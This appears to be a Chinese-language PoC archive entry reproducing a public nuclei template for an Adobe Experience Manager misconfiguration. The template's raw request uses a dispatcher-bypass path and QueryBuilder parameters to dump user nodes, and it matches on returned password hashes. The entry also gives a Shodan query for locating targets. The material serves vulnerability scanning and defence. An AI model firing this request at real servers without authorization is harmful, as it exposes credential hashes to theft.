---
title: 'aem-hash-querybuilder: Query hashed password via QueryBuilder Servlet'
cve: ''
severity: 中危
type: ''
vendor: adobe
product: aem-hash-querybuilder
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-hash-querybuilder.yaml
biupoc_url: https://poc.biu.life/ti/3OLyd2YBFzJ6P9-BT7rK9Oqpdd2Ds4-1l6JFf6YGXRjyaJ_wg99ORpSr6ohgIxs1Rm_Z0ZWDAmaCdUy8AlBo-geICvmYjXVL72Zd8eRHBmI
references:
- https://beaglesecurity.com/blog/vulnerability/query-hashed-password-via-querybuilder-servlet.html
- https://www.tenable.com/plugins/was/115065
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-querybuilder-json-servlet.yaml
- https://slcyber.io/research-center/finding-critical-bugs-in-adobe-experience-manager/
- https://x.com/DhiyaneshDK/status/1379141858689839106
- https://github.com/Elsfa7-110/kenzer-templates
---

# aem-hash-querybuilder: Query hashed password via QueryBuilder Servlet

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3OLyd2YBFzJ6P9-BT7rK9Oqpdd2Ds4-1l6JFf6YGXRjyaJ_wg99ORpSr6ohgIxs1Rm_Z0ZWDAmaCdUy8AlBo-geICvmYjXVL72Zd8eRHBmI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：aem-hash-querybuilder
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AEM hased password can be queried via QueryBuilder Servlet.

## PoC

```yaml
id: aem-hash-querybuilder

info:
  name: Query hashed password via QueryBuilder Servlet
  author: DhiyaneshDk
  severity: medium
  description: AEM hased password can be queried via QueryBuilder Servlet.
  reference:
    - https://twitter.com/AEMSecurity/status/1372392101829349376
  classification:
    cpe: cpe:2.3:a:adobe:acs_aem_commons:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    vendor: adobe
    product: acs_aem_commons
    shodan-query: http.component:"Adobe Experience Manager"
  tags: aem,misconfig,vuln

http:
  - raw:
      - |
        GET /bin/querybuilder.json.;%0aa.css?p.hits=full&property=rep:authorizableId&type=rep:User HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
        Accept-Language: en-US,en;q=0.5
        Accept-Encoding: gzip, deflate

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - '"success":true'
          - 'rep:password'
        condition: and
# digest: 490a00463044022006ec8d7671dea9387155b2d1c1c058e7297c8350244a191bef5aee84b0637c8e0220419bd8b6f7c1da4dfb53b6b19af95d697475fef1b78fb377a311b64cd0e6dd21:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-hash-querybuilder-query-hashed-password-via-querybuilder-servlet.yaml`](../../pocs/2025/2025_aem-hash-querybuilder-query-hashed-password-via-querybuilder-servlet.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-hash-querybuilder.yaml
- https://beaglesecurity.com/blog/vulnerability/query-hashed-password-via-querybuilder-servlet.html
- https://www.tenable.com/plugins/was/115065
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-querybuilder-json-servlet.yaml
- https://slcyber.io/research-center/finding-critical-bugs-in-adobe-experience-manager/
- https://x.com/DhiyaneshDK/status/1379141858689839106
- https://github.com/Elsfa7-110/kenzer-templates
